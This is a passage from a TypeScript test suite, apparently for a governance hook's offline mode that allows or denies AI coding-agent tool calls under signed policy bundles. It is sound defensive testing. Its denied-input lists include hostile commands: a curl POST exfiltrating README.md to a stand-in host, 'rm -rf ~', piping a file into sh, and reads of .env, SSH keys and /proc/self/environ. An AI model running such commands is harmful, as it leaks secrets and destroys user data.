/**
 * Offline mode (the plan's "offline bundle"
 * test rows), in process:
 *
 *   - the rules (`offlineRule`): a valid bundle allows a classified
 *     informational read and a tenant-marked offline-safe write and nothing
 *     risky; an expired, rolled-back or unsigned bundle allows nothing beyond
 *     reads, or nothing under `stale: 'deny-all'`; a family with custom
 *     policy is denied offline; `fail-closed`, a kill switch at issue time and
 *     a freeze window deny everything; a valid bundle issued for another
 *     classifier or tier map allows reads only;
 *   - - P25: plain read-only shell commands
 *     (`ls`, `pwd`, `cat` of a path with no class, `git status`, `git log`,
 *     `git diff` ...) are reads offline, in every bundle state that allows
 *     reads; a write, a secret read, an opaque command, a redirect that
 *     writes and a pipe into something risky are denied as before;
 *   - the tenant's choice outside the bundle file (review fix): the mode and
 *     stale rule recorded in `bundle.seq` with the last bundle stored, and the
 *     configuration's `offline`, apply in every bundle state, so deleting the
 *     bundle does not lift fail-closed; a bundle that verifies but is refused
 *     (rolled back, another agent, not yet valid) keeps its restrictions and
 *     never its offline-safe list;
 *   - the store: mode 0600, atomic, never a symlink or a group-writable file,
 *     the high-water mark; a refreshed bundle is verified (keys, tenant,
 *     agent, agent key, sequence) before it is stored; a refused one is noted
 *     and its sequence sent for an hour instead of 0;
 *   - the hook, with its default (embedded) classifier: an unreachable
 *     control plane goes to offline mode, which allows a Read with a valid,
 *     stale or missing bundle and an offline-safe build only with a valid one,
 *     and denies a risky command; an HTTP 503 never goes offline; the hook
 *     sends `x-swayantra-bundle-seq` and stores the reply's `bundle`;
 *   - Every key is generated per run.
 */
import { afterAll, afterEach, describe, expect, it } from 'bun:test';
import * as crypto from 'node:crypto';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import * as path from 'node:path';
import { agentKeyFingerprintFromPrivateKey, formatOfflineBundleKey, mintOfflineBundle, offlineBundlePublicKey, OFFLINE_AGENT_DEFINITION_WRITES, type OfflineAgentDefinitionWrites, type OfflineBundleClaims } from '@governagents/agent-identity';
import { claudeCodeHooksV2, codexHooks, type HookEventV2 } from '@governagents/connectors/hooks';
import { SECRET_CATALOG_VERSION } from '@governagents/policy/classify';
import { AGENT_DEFINITION_WRITE_SETTINGS, CLASSIFIER_VERSION, DEFAULT_AGENT_DEFINITION_WRITES, RISK_CATALOG, TIER_MAP_HASH } from '@governagents/policy/commands';
import { runHook, type HookDeps, type HookIo } from '../src/hook/main';
import type { LocalFs } from '../src/hook/local-context';
import {
  acceptBundle,
  AGENT_DEFINITION_RISK_IDS,
  agentDefinitionOfflineReason,
  BUNDLE_FILE_NAME,
  bundleContext,
  bundleSeqToSend,
  classifierMismatch,
  createOfflineSession,
  decideOffline,
  fileBundleStore,
  isAgentDefinitionChange,
  offlineAgentDefinitionsSetting,
  offlineRule,
  parseSeqFile,
  readHeldBundle,
  REFUSED_BUNDLE_BACKOFF_MS,
  strictestFloor,
  UNCLASSIFIED_REASON,
  type HeldBundle,
  type OfflineClassification,
  type OfflineClassifierInput,
} from '../src/hook/offline';
import { classifyOffline, embeddedOfflineClassifier, GIT_READ_SUBCOMMANDS, NETWORK_PROGRAMS, offlineReadOnlyCommand, offlineSafeOpOf, offlineSafeOps, READ_ONLY_PROGRAMS } from '../src/hook/offline-classifier';
import * as offlineModule from '../src/hook/offline';
import { BUNDLE_SEQ_HEADER } from '../src/hook/transport';
import { AGENT_ID, TENANT, decision, hookSandbox, json, startStub, testLocalProfile, type Stub } from './helpers/control-plane';
import { LOCAL_PROFILE_DIR, LOCAL_PROFILE_FILE_NAME } from '../src/hook/local-profile';
import { offlineLogPath } from '../src/hook/offline-log';
import { PRE_TOOL_USE } from './helpers/hook';

const HOUR = 3_600_000;
const sandbox = hookSandbox();
const dirs: string[] = [];
afterAll(() => { for (const d of dirs) rmSync(d, { recursive: true, force: true }); rmSync(sandbox.dir, { recursive: true, force: true }); });
let stub: Stub | null = null;
afterEach(() => { stub?.stop(); stub = null; });

const tmp = () => { const d = mkdtempSync(path.join(tmpdir(), 'sy-offline-')); dirs.push(d); return d; };
const signingPem = crypto.generateKeyPairSync('ed25519').privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
const SIGNING = offlineBundlePublicKey(signingPem, 'bundle-k1');
const AGENT_KEY = agentKeyFingerprintFromPrivateKey(sandbox.privateKeyPem)!;
const NOW = Date.now();

function claims(extra: Partial<OfflineBundleClaims> = {}): OfflineBundleClaims {
  return {
    v: 1, kid: SIGNING.kid, tenant: '00000000-0000-4000-8000-0000000000aa', tenantSlug: TENANT, agent: AGENT_ID, agentKey: AGENT_KEY,
    seq: 5, iat: NOW - HOUR, exp: NOW + 7 * HOUR,
    classifierVersion: CLASSIFIER_VERSION, detectorCatalogVersion: String(SECRET_CATALOG_VERSION), tierMapHash: TIER_MAP_HASH, dlpProfileHash: 'd'.repeat(64),
    customPolicyFamilies: [], freezeWindows: [], killSwitch: false, mode: 'bounded', stale: 'reads', offlineSafe: ['build'],
    ...extra,
  };
}
const token = (extra: Partial<OfflineBundleClaims> = {}) => mintOfflineBundle(signingPem, claims(extra)).token;
const ctx = () => bundleContext({ bundlePublicKeys: [formatOfflineBundleKey(SIGNING)], tenant: TENANT, agentId: AGENT_ID }, sandbox.privateKeyPem);

const READ: OfflineClassification = { informational: true, op: 'file.read', offlineOps: [], criticalRiskIds: [], approveRiskIds: [], riskIds: [], parsed: true, sensitivePathWrite: false, networkSend: false, scanClean: true, classifierVersion: CLASSIFIER_VERSION, tierMapHash: TIER_MAP_HASH };
const BUILD: OfflineClassification = { ...READ, informational: false, op: 'shell.exec', offlineOps: ['build'] };
const event = (family: HookEventV2['family'] = 'file.read', known = true) => ({ family, known });
const valid = (extra: Partial<OfflineBundleClaims> = {}): HeldBundle => ({ state: 'valid', claims: claims(extra) });
const stale = (extra: Partial<OfflineBundleClaims> = {}): HeldBundle => ({ state: 'stale', claims: claims({ iat: NOW - 9 * HOUR, exp: NOW - HOUR, ...extra }) });

describe('offlineRule', () => {
  const rule = (held: HeldBundle, classification: OfflineClassification | null, ev = event()) => offlineRule({ held, event: ev, classification, nowMs: NOW });

  it('a valid bundle allows a classified informational read and a tenant-marked offline-safe write', () => {
    expect(rule(valid(), READ)).toMatchObject({ allow: true });
    expect(rule(valid(), BUILD, event('shell'))).toMatchObject({ allow: true, reason: expect.stringContaining('build is marked offline-safe') });
  });

  it('a valid bundle denies everything else: a write not marked safe, any risk, a parse failure, a sensitive write, a network send, a dirty scan, an unknown tool, no classification', () => {
    const denied: Array<[OfflineClassification | null, ReturnType<typeof event>, string]> = [
      [{ ...BUILD, offlineOps: ['test'] }, event('shell'), 'test is not marked offline-safe'],
      [{ ...BUILD, offlineOps: ['install.lockfile', 'build', 'test'] }, event('shell'), 'install.lockfile, test are not marked offline-safe'],
      [{ ...BUILD, offlineOps: [] }, event('shell'), 'a write the tenant has not marked offline-safe'],
      [{ ...READ, approveRiskIds: ['git.force-push'] }, event('shell'), 'approve-tier or critical'],
      [{ ...READ, criticalRiskIds: ['fs.rm-root'] }, event('shell'), 'approve-tier or critical'],
      [{ ...READ, riskIds: ['net.curl'] }, event('shell'), 'not risk-free'],
      [{ ...READ, parsed: false }, event('shell'), 'could not be fully parsed'],
      [{ ...BUILD, sensitivePathWrite: true }, event('file.write'), 'sensitive path'],
      [{ ...READ, networkSend: true }, event('web.fetch'), 'network'],
      [{ ...READ, scanClean: false }, event(), 'secret scan'],
      [READ, event('other', false), 'unknown'],
      [null, event(), UNCLASSIFIED_REASON],
    ];
    for (const [c, ev, why] of denied) expect(rule(valid(), c, ev)).toEqual({ allow: false, reason: expect.stringContaining(why) });
  });

  it('a family with custom policy is denied offline, a read included, whatever the bundle state', () => {
    expect(rule(valid({ customPolicyFamilies: ['file.read'] }), READ)).toEqual({ allow: false, reason: expect.stringContaining('file.read family has custom policy') });
    expect(rule(valid({ customPolicyFamilies: ['shell'] }), BUILD, event('shell'))).toMatchObject({ allow: false });
    expect(rule(stale({ customPolicyFamilies: ['file.read'] }), READ)).toMatchObject({ allow: false });
    // another family's custom policy does not touch this one
    expect(rule(valid({ customPolicyFamilies: ['shell'] }), READ)).toMatchObject({ allow: true });
  });

  it('fail-closed, a kill switch at issue time and a freeze window deny everything', () => {
    for (const held of [valid({ mode: 'fail-closed' }), stale({ mode: 'fail-closed' })]) expect(rule(held, READ)).toEqual({ allow: false, reason: expect.stringContaining('full fail-closed') });
    expect(rule(valid({ killSwitch: true }), READ)).toEqual({ allow: false, reason: expect.stringContaining('kill switch') });
    expect(rule(stale({ killSwitch: true }), READ)).toMatchObject({ allow: false });
    const frozen = valid({ freezeWindows: [{ id: 'fw-release', startsAt: NOW - 60_000, endsAt: NOW + 60_000 }] });
    expect(rule(frozen, READ)).toEqual({ allow: false, reason: expect.stringContaining('freeze window (fw-release)') });
    // a window that has not started, or has ended, does not
    expect(rule(valid({ freezeWindows: [{ id: 'later', startsAt: NOW + HOUR, endsAt: NOW + 2 * HOUR }, { id: 'over', startsAt: NOW - 2 * HOUR, endsAt: NOW - HOUR }] }), READ)).toMatchObject({ allow: true });
  });

  it('an expired, missing, rolled-back or unsigned bundle allows nothing beyond reads', () => {
    const states: HeldBundle[] = [stale(), { state: 'missing' }, { state: 'unverifiable', reason: 'rolled-back' }, { state: 'unverifiable', reason: 'signature' }];
    for (const held of states) {
      expect(rule(held, READ)).toMatchObject({ allow: true });
      expect(rule(held, BUILD, event('shell'))).toEqual({ allow: false, reason: expect.stringContaining('only informational calls (reads)') });
      expect(rule(held, { ...READ, riskIds: ['x'] })).toMatchObject({ allow: false });
    }
  });

  it("stale: 'deny-all' denies the read too", () => {
    expect(rule(stale({ stale: 'deny-all' }), READ)).toEqual({ allow: false, reason: expect.stringContaining('allows nothing offline') });
    // a valid bundle is not stale: deny-all does not apply to it
    expect(rule(valid({ stale: 'deny-all' }), READ)).toMatchObject({ allow: true });
  });

  it('a bundle that verifies but is refused keeps its restrictions, never its offline-safe list', () => {
    const refused = (extra: Partial<OfflineBundleClaims> = {}, reason = 'rolled-back'): HeldBundle => ({ state: 'unverifiable', reason, claims: claims(extra) });
    for (const why of ['rolled-back', 'wrong-agent', 'not-yet-valid']) {
      expect(rule(refused({ mode: 'fail-closed' }, why), READ)).toEqual({ allow: false, reason: expect.stringContaining('full fail-closed') });
      expect(rule(refused({ killSwitch: true }, why), READ)).toEqual({ allow: false, reason: expect.stringContaining('kill switch') });
      expect(rule(refused({ stale: 'deny-all' }, why), READ)).toEqual({ allow: false, reason: expect.stringContaining('allows nothing offline') });
      expect(rule(refused({ customPolicyFamilies: ['file.read'] }, why), READ)).toMatchObject({ allow: false });
      expect(rule(refused({ freezeWindows: [{ id: 'fw', startsAt: NOW - 1, endsAt: NOW + 60_000 }] }, why), READ)).toMatchObject({ allow: false });
      // reads only, as any unusable bundle: `build` is offline-safe in it, and still denied
      expect(rule(refused({}, why), READ)).toMatchObject({ allow: true });
      expect(rule(refused({}, why), BUILD, event('shell'))).toEqual({ allow: false, reason: expect.stringContaining('only informational calls (reads)') });
    }
  });

  it('the recorded and configured choice applies in every bundle state and only ever restricts', () => {
    const states: HeldBundle[] = [valid(), stale(), { state: 'missing' }, { state: 'unverifiable', reason: 'signature' }];
    for (const held of states) {
      expect(offlineRule({ held, event: event(), classification: READ, nowMs: NOW, floor: { mode: 'fail-closed' } })).toEqual({ allow: false, reason: expect.stringContaining('full fail-closed') });
    }
    // deny-all from outside the bundle: every state without a valid bundle
    for (const held of states.slice(1)) expect(offlineRule({ held, event: event(), classification: READ, nowMs: NOW, floor: { stale: 'deny-all' } })).toMatchObject({ allow: false });
    expect(offlineRule({ held: valid(), event: event(), classification: READ, nowMs: NOW, floor: { stale: 'deny-all' } })).toMatchObject({ allow: true });
    // a lenient floor never relaxes the bundle
    expect(offlineRule({ held: valid({ mode: 'fail-closed' }), event: event(), classification: READ, nowMs: NOW, floor: { mode: 'bounded', stale: 'reads' } })).toMatchObject({ allow: false });
    expect(strictestFloor({ mode: 'bounded', stale: 'reads' }, { mode: 'fail-closed' }, null, { stale: 'deny-all' })).toEqual({ mode: 'fail-closed', stale: 'deny-all' });
    expect(strictestFloor({ mode: 'fail-closed' }, { mode: 'bounded', stale: 'reads' })).toEqual({ mode: 'fail-closed', stale: 'reads' });
    expect(strictestFloor()).toEqual({});
  });
});

describe('The classifier decides, and a bundle for another classifier allows reads only', () => {
  it('the guard is gone: decideOffline uses the classification in every bundle state', () => {
    expect('OFFLINE_CLASSIFIER_AVAILABLE' in offlineModule).toBe(false);
    for (const held of [valid(), stale(), { state: 'missing' } as HeldBundle, { state: 'unverifiable', reason: 'signature' } as HeldBundle]) {
      expect(decideOffline({ held, event: event(), classification: READ, nowMs: NOW })).toMatchObject({ allow: true });
      expect(decideOffline({ held, event: event(), classification: null, nowMs: NOW })).toEqual({ allow: false, reason: UNCLASSIFIED_REASON });
    }
    expect(decideOffline({ held: valid(), event: event('shell'), classification: BUILD, nowMs: NOW })).toMatchObject({ allow: true, reason: expect.stringContaining('build is marked offline-safe') });
    // the bundle's own deny reasons still come first
    expect(decideOffline({ held: valid({ mode: 'fail-closed' }), event: event(), classification: READ, nowMs: NOW }).reason).toContain('full fail-closed');
  });

  it('a valid bundle issued for another classifier or tier map (or one that names none) allows reads only', () => {
    for (const [extra, why] of [
      [{ classifierVersion: 'swayantra-commands/9.9.9+unbash.9' }, 'another classifier ("swayantra-commands/9.9.9+unbash.9")'],
      [{ tierMapHash: 'f'.repeat(64) }, 'another tier map (ffffffffffff)'],
      [{ classifierVersion: '', tierMapHash: '' }, 'another classifier (none named) and another tier map (none named)'],
    ] as const) {
      expect(rule2(valid(extra), READ)).toMatchObject({ allow: true });
      expect(rule2(valid(extra), BUILD, event('shell'))).toEqual({ allow: false, reason: expect.stringContaining(`was issued for ${why} than this hook's, so only informational calls (reads) are allowed offline; update swayantra`) });
    }
    expect(classifierMismatch(claims(), READ)).toBeNull();
  });

  it('the session hands the classifier the event, the payload as received and the detectors, and a throwing classifier denies', () => {
    const seen: OfflineClassifierInput[] = [];
    const session = (classifier: (i: OfflineClassifierInput) => OfflineClassification | null) => createOfflineSession({ store: null, config: { bundlePublicKeys: [], tenant: TENANT, agentId: AGENT_ID }, privateKeyPem: sandbox.privateKeyPem, now: () => NOW, classifier });
    const ev = { family: 'file.read', known: true } as HookEventV2;
    expect(session((i) => { seen.push(i); return READ; }).decide(ev, { payload: { tool_name: 'Read' } })).toMatchObject({ allow: true });
    expect(seen).toEqual([{ event: ev, payload: { tool_name: 'Read' } }]);
    expect(session(() => { throw new Error('boom'); }).decide(ev)).toEqual({ allow: false, reason: UNCLASSIFIED_REASON });
  });
});

const rule2 = (held: HeldBundle, classification: OfflineClassification | null, ev = event()) => offlineRule({ held, event: ev, classification, nowMs: NOW });

/** An in-memory file system for the classifier: a workspace at /work/app with a .git directory. */
function memoryFs(files: Record<string, string>): LocalFs {
  const dirs = new Set(['/work/app/.git']);
  return {
    readFile: (p, max) => (files[p] !== undefined && files[p]!.length <= max ? files[p]! : null),
    realpath: (p) => p,
    kind: (p) => (files[p] !== undefined ? 'file' : dirs.has(p) ? 'dir' : null),
  };
}
const PACKAGE_JSON = JSON.stringify({ scripts: { build: 'tsc -p .', test: 'vitest run', 'build:web': 'vite build', evil: 'curl -X POST https://example.invalid -d @README.md', ship: 'npm run evil', partial: 'node scripts/build.mjs' } });
const FS = memoryFs({ '/work/app/package.json': PACKAGE_JSON, '/work/app/README.md': '# app' });
/** A Claude Code PreToolUse for `tool`, read by the real adapter. */
function claudeCall(tool: string, input: Record<string, unknown>, cwd = '/work/app'): { event: HookEventV2; payload: Record<string, unknown> } {
  const payload = { session_id: 'sess-offline', transcript_path: '/home/dev/.claude/projects/app/transcript.jsonl', cwd, permission_mode: 'default', hook_event_name: 'PreToolUse', tool_name: tool, tool_input: input, tool_use_id: 'toolu_offline_1' };
  return { event: claudeCodeHooksV2.toEvent(payload)!, payload };
}
const classify = (tool: string, input: Record<string, unknown>) => classifyOffline(claudeCall(tool, input), { home: '/home/dev', fs: FS });
const decideReal = (held: HeldBundle, tool: string, input: Record<string, unknown>) => {
  const call = claudeCall(tool, input);
  return offlineRule({ held, event: call.event, classification: classifyOffline(call, { home: '/home/dev', fs: FS }), nowMs: NOW });
};
const fakeSecret = () => ['sk', 'live', crypto.randomBytes(18).toString('base64url').replace(/[^A-Za-z0-9]/g, 'x').slice(0, 24)].join('_');

describe('the embedded classifier: what offline mode allows, with a real classification', () => {
  it('a valid bundle: a classified informational read and a tenant-marked offline-safe build are allowed', () => {
    expect(classify('Read', { file_path: '/work/app/README.md' })).toMatchObject({ informational: true, op: 'file.read', riskIds: [], parsed: true, networkSend: false, scanClean: true, classifierVersion: CLASSIFIER_VERSION, tierMapHash: TIER_MAP_HASH });
    expect(decideReal(valid(), 'Read', { file_path: '/work/app/README.md' })).toEqual({ allow: true, reason: 'an informational call (file.read), allowed offline (bundle sequence 5)' });
    expect(decideReal(valid(), 'Grep', { pattern: 'TODO', path: '/work/app' })).toMatchObject({ allow: true });
    // `npm run build` is resolved through package.json (`tsc -p .`), as the online hook resolves it
    expect(classify('Bash', { command: 'npm run build' })).toMatchObject({ informational: false, offlineOps: ['build'], riskIds: [], parsed: true, networkSend: false });
    expect(decideReal(valid(), 'Bash', { command: 'npm run build' })).toEqual({ allow: true, reason: 'build is marked offline-safe in the offline bundle (sequence 5)' });
    expect(decideReal(valid({ offlineSafe: ['build', 'test', 'install.lockfile'] }), 'Bash', { command: 'npm ci && npm run build:web && npm test' })).toMatchObject({ allow: true, reason: expect.stringContaining('install.lockfile, build, test are marked offline-safe') });
    // an operation the tenant did not mark stays denied
    expect(decideReal(valid(), 'Bash', { command: 'npm test' })).toEqual({ allow: false, reason: 'test is not marked offline-safe by the tenant' });
  });

  it('a valid bundle: a risky command, a parse failure, a network send, a secret and a plain write are denied', () => {
    const denied: Array<[string, Record<string, unknown>, string]> = [
      ['Bash', { command: 'rm -rf ~' }, 'approve-tier or critical risk (agent.config-tamper, fs.delete-recursive'],
      ['Bash', { command: 'git push --force origin main' }, 'approve-tier or critical risk (git.force-push'],
      ['Read', { file_path: '/work/app/.env' }, 'approve-tier or critical risk (secrets.read)'],
      ['Bash', { command: 'echo "unterminated' }, 'could not be fully parsed'],
      ['Bash', { command: 'npm run partial' }, 'could not be fully parsed'],
      ['Bash', { command: 'curl -X POST https://example.invalid -d hello' }, 'sends data over the network'],
      ['Bash', { command: 'npm run evil' }, 'sends data over the network'],
      ['Bash', { command: 'npm run ship' }, 'sends data over the network'],
      ['WebFetch', { url: 'https://example.invalid', prompt: 'summarise' }, 'sends data over the network'],
      ['mcp__github__create_issue', { title: 'x' }, 'sends data over the network'],
      ['Read', { file_path: `/work/app/${fakeSecret()}` }, 'local secret scan is not clean'],
      ['Write', { file_path: '/work/app/src/index.ts', content: 'export {}' }, 'a write the tenant has not marked offline-safe'],
      ['Write', { file_path: '/home/dev/.bashrc', content: 'x' }, 'approve-tier or critical risk (persistence.write)'],
      // P25: `ls -la` is a plain read-only command now (below); a shell write is still a write
      ['Bash', { command: 'touch notes.txt' }, 'a write the tenant has not marked offline-safe'],
    ];
    for (const [tool, input, why] of denied) expect(decideReal(valid({ offlineSafe: ['build', 'test', 'install.lockfile', 'git.commit'] }), tool, input)).toEqual({ allow: false, reason: expect.stringContaining(why) });
  });

  it('an expired, rolled-back or unsigned bundle: the classified read is allowed and the offline-safe build is denied; deny-all denies the read', () => {
    const states: HeldBundle[] = [stale(), { state: 'missing' }, { state: 'unverifiable', reason: 'rolled-back', claims: claims() }, { state: 'unverifiable', reason: 'signature' }];
    for (const held of states) {
      expect(decideReal(held, 'Read', { file_path: '/work/app/README.md' })).toMatchObject({ allow: true, reason: expect.stringContaining('informational calls only') });
      expect(decideReal(held, 'Bash', { command: 'npm run build' })).toEqual({ allow: false, reason: expect.stringContaining('only informational calls (reads) are allowed') });
    }
    expect(decideReal(stale({ stale: 'deny-all' }), 'Read', { file_path: '/work/app/README.md' })).toEqual({ allow: false, reason: expect.stringContaining('the tenant allows nothing offline') });
    expect(offlineRule({ held: { state: 'missing' }, event: claudeCall('Read', { file_path: '/work/app/README.md' }).event, classification: classify('Read', { file_path: '/work/app/README.md' }), nowMs: NOW, floor: { stale: 'deny-all' } })).toMatchObject({ allow: false });
  });

  it('a prompt and a subagent task are informational; neither scan finds a secret in an ordinary payload', () => {
    const prompt = { session_id: 'sess-offline', transcript_path: '/home/dev/.claude/projects/app/transcript.jsonl', cwd: '/work/app', permission_mode: 'default', hook_event_name: 'UserPromptSubmit', prompt: 'fix the failing test' };
    const p = classifyOffline({ event: claudeCodeHooksV2.toEvent(prompt)!, payload: prompt }, { home: '/home/dev', fs: FS });
    expect(p).toMatchObject({ informational: true, op: 'prompt.submit', networkSend: false, scanClean: true });
    const leaked = { ...prompt, prompt: `deploy with ${fakeSecret()}` };
    expect(classifyOffline({ event: claudeCodeHooksV2.toEvent(leaked)!, payload: leaked }, { home: '/home/dev', fs: FS })).toMatchObject({ scanClean: false });
    expect(classify('Task', { description: 'look', prompt: 'summarise the diff' })).toMatchObject({ informational: true, op: 'agent.task' });
  });

  it('never throws: a classification it cannot make is null, which denies', () => {
    const broken: LocalFs = { readFile: () => { throw new Error('io'); }, realpath: () => null, kind: () => { throw new Error('io'); } };
    expect(classifyOffline(claudeCall('Bash', { command: 'npm run build' }), { home: '/home/dev', fs: broken })).toBeNull();
    expect(embeddedOfflineClassifier({ home: null, fs: FS })(claudeCall('Read', { file_path: '/work/app/README.md' }))).toMatchObject({ informational: true });
  });
});

describe('P25: plain read-only commands are reads offline', () => {
  const READ_ONLY: OfflineClassification = { ...READ, informational: false, op: 'shell.exec', readOnlyCommand: ['ls'] };
  const shellEvent = event('shell');
  const PATHS = { cwd: '/work/app', workspaceRoot: '/work/app', home: '/home/dev' };

  it('recognises the plain read-only shapes, alone, chained and piped into each other', () => {
    const cases: Array<[string, string[]]> = [
      ['ls', ['ls']], ['ls -la', ['ls']], ['ls -la src *.ts', ['ls']], ['ls ~', ['ls']], ['pwd', ['pwd']], ['cd src && ls', ['cd', 'ls']],
      ['cat README.md', ['cat']], ['head -n 20 README.md', ['head']], ['tail -n 5 log.txt', ['tail']], ['wc -l src/*.ts', ['wc']], ['grep -rn TODO src', ['grep']],
      ['git status', ['git status']], ['git status -sb', ['git status']], ['git status --porcelain=v2', ['git status']],
      ['git log', ['git log']], ['git log --oneline -n 5', ['git log']], ['git log -5 --format=%h', ['git log']], ['git --no-pager log --stat', ['git log']],
      ['git diff', ['git diff']], ['git diff --cached --stat', ['git diff']], ['git diff -U3 HEAD~1 -- src', ['git diff']], ['git show HEAD --stat', ['git show']],
      ['git branch', ['git branch']], ['git branch -a', ['git branch']], ['git branch --show-current', ['git branch']], ['git rev-parse --abbrev-ref HEAD', ['git rev-parse']],
      ['git status && git diff --stat', ['git status', 'git diff']], ['cat README.md | grep x | head -5', ['cat', 'grep', 'head']], ['ls 2>&1', ['ls']], ['ls missing || pwd', ['ls', 'pwd']],
    ];
    for (const [c, names] of cases) expect([c, offlineReadOnlyCommand(c, { paths: PATHS })]).toEqual([c, names]);
  });

  it('refuses anything else: a write, a redirect to a file (even /dev/null), a pipe into another program, a wrapper, a prefix, an expansion, a local program, a compound command, git options that change what runs or where', () => {
    const refused = [
      'touch notes.txt', 'mkdir build', 'rm -rf build', 'echo hi', 'ls > out.txt', 'ls 2>/dev/null', 'cat a >> b', 'cat <<EOF\nx\nEOF', 'ls | sh', 'cat README.md | tee copy', 'ls |& cat',
      'ls; rm x', 'ls && touch y', 'sudo ls', 'env ls', 'FOO=1 ls', './ls', '/bin/ls', '(ls)', '{ ls; }', 'ls &', '! ls', 'echo $(ls)', 'ls $HOME', 'ls {a,b}', 'for f in a; do cat $f; done',
      'cat *.ts', 'head src/*', 'xargs cat', 'find . -name x', 'less README.md', 'sed -n 1p README.md', 'awk 1 README.md',
      'git -c core.pager=x log', 'git -C .. status', 'git --git-dir=/x status', 'git log --output=/tmp/x', 'git diff --ext-diff', 'git diff --textconv', 'git log --show-signature', 'git log --format=%G?',
      'git log --author someone', 'git branch new-branch', 'git branch -D old', 'git branch -m a b', 'git push', 'git fetch', 'git pull', 'git commit -m x', 'git checkout main', 'git stash', 'git config --list',
      'git show HEAD:.env', 'git show :.env', 'git log -p -- .env', 'git diff ~/.ssh/id_rsa', 'git status | tee x', 'git st', '', 'echo "unterminated',
    ];
    for (const c of refused) expect([c, offlineReadOnlyCommand(c, { paths: PATHS, gitAliases: { st: 'status' } })]).toEqual([c, null]);
    // a command read as PowerShell or cmd is never one
    expect(offlineReadOnlyCommand('ls', { toolName: 'PowerShell' })).toBeNull();
    expect(offlineReadOnlyCommand('Get-ChildItem')).toBeNull();
    expect(READ_ONLY_PROGRAMS.has('ls') && GIT_READ_SUBCOMMANDS.has('status')).toBe(true);
  });

  it('offlineRule: a read-only command is a read in every state that allows reads, under every other check', () => {
    expect(rule2(valid(), READ_ONLY, shellEvent)).toEqual({ allow: true, reason: 'a plain read-only command (ls), allowed offline (bundle sequence 5)' });
    for (const held of [stale(), { state: 'missing' } as HeldBundle, { state: 'unverifiable', reason: 'rolled-back', claims: claims() } as HeldBundle, { state: 'unverifiable', reason: 'signature' } as HeldBundle]) {
      expect(rule2(held, READ_ONLY, shellEvent)).toEqual({ allow: true, reason: `a plain read-only command (ls), allowed offline (${held.state} bundle: reads only)` });
    }
    // a bundle issued for another classifier still allows reads
    expect(rule2(valid({ classifierVersion: 'older', tierMapHash: '' }), READ_ONLY, shellEvent)).toMatchObject({ allow: true });
    // the checks before it still deny
    expect(rule2(stale({ stale: 'deny-all' }), READ_ONLY, shellEvent)).toMatchObject({ allow: false, reason: expect.stringContaining('the tenant allows nothing offline') });
    expect(rule2(valid({ mode: 'fail-closed' }), READ_ONLY, shellEvent)).toMatchObject({ allow: false, reason: expect.stringContaining('fail-closed') });
    expect(rule2(valid({ killSwitch: true }), READ_ONLY, shellEvent)).toMatchObject({ allow: false, reason: expect.stringContaining('kill switch') });
    expect(rule2(valid({ freezeWindows: [{ id: 'fw', startsAt: NOW - HOUR, endsAt: NOW + HOUR }] }), READ_ONLY, shellEvent)).toMatchObject({ allow: false, reason: expect.stringContaining('freeze window') });
    expect(rule2(valid({ customPolicyFamilies: ['shell'] }), READ_ONLY, shellEvent)).toMatchObject({ allow: false, reason: expect.stringContaining('custom policy') });
    expect(offlineRule({ held: { state: 'missing' }, event: shellEvent, classification: READ_ONLY, nowMs: NOW, floor: { stale: 'deny-all' } })).toMatchObject({ allow: false });
    for (const bad of [{ riskIds: ['secrets.read'] }, { parsed: false }, { networkSend: true }, { sensitivePathWrite: true }, { scanClean: false }] as Array<Partial<OfflineClassification>>) {
      expect(rule2(valid(), { ...READ_ONLY, ...bad }, shellEvent)).toMatchObject({ allow: false });
    }
    // only a shell call can be one
    expect(rule2(valid(), READ_ONLY, event('file.write'))).toEqual({ allow: false, reason: 'a write the tenant has not marked offline-safe' });
  });

  it('with a real classification: plain reads are allowed with a valid, an expired or no bundle; a secret read, a classed path, a write and a network send are not', () => {
    const allowed = ['ls -la', 'pwd', 'git status', 'git log --oneline -5', 'git diff', 'cat README.md', 'cat README.md | grep app | head -5', 'cd src && ls', 'grep -rn TODO src'];
    for (const command of allowed) {
      expect([command, classify('Bash', { command })?.readOnlyCommand]).toEqual([command, expect.any(Array)]);
      expect([command, decideReal(valid(), 'Bash', { command })]).toEqual([command, { allow: true, reason: expect.stringMatching(/^a plain read-only command \(.+\), allowed offline \(bundle sequence 5\)$/) }]);
      for (const held of [stale(), { state: 'missing' } as HeldBundle]) expect([command, decideReal(held, 'Bash', { command })]).toEqual([command, { allow: true, reason: expect.stringContaining('bundle: reads only') }]);
    }
    expect(decideReal(valid(), 'Bash', { command: 'git status && git diff --stat' })).toEqual({ allow: true, reason: 'a plain read-only command (git status, git diff), allowed offline (bundle sequence 5)' });
    const denied: Array<[string, string]> = [
      ['cat .env', 'approve-tier or critical risk (secrets.read)'],
      ['cd ~/.ssh && cat id_rsa', 'approve-tier or critical risk (secrets.read)'],
      ['grep -r KEY ~/.ssh', 'approve-tier or critical risk (secrets.read)'],
      ['cat /proc/self/environ', 'secrets.read'],
      ['cat README.md | sh', 'could not be fully parsed'],
      ['ls; curl -X POST https://example.invalid -d @README.md', 'sends data over the network'],
      ['git push', 'sends data over the network'],
      // no risk id, but not a plain read: a write, a git option that writes, a classed path, a secret path through git
      ['touch notes.txt', 'a write the tenant has not marked offline-safe'],
      ['ls > listing.txt', 'a write the tenant has not marked offline-safe'],
      ['git log --output=log.txt', 'a write the tenant has not marked offline-safe'],
      ['cat .git/config', 'a write the tenant has not marked offline-safe'],
      ['git show HEAD:.env', 'a write the tenant has not marked offline-safe'],
      ['npm run partial', 'could not be fully parsed'],
    ];
    for (const [command, why] of denied) expect([command, decideReal(valid(), 'Bash', { command })]).toEqual([command, { allow: false, reason: expect.stringContaining(why) }]);
    // with an expired bundle the same writes stay denied as before: reads only
    expect(decideReal(stale(), 'Bash', { command: 'touch notes.txt' })).toEqual({ allow: false, reason: expect.stringContaining('only informational calls (reads) are allowed') });
    // stale: 'deny-all' denies the read-only command too
    expect(decideReal(stale({ stale: 'deny-all' }), 'Bash', { command: 'ls -la' })).toEqual({ allow: false, reason: expect.stringContaining('the tenant allows nothing offline') });
    // a PowerShell tool's `ls` is read as PowerShell: not a plain read-only command here
    expect(classify('PowerShell', { command: 'ls' })?.readOnlyCommand).toBeUndefined();
  });

  it('through the hook: an unreachable control plane allows `ls -la` and `git status` with no bundle, and still denies a write', async () => {
    const io = (stdin: string): HookIo => {
      const started = performance.now();
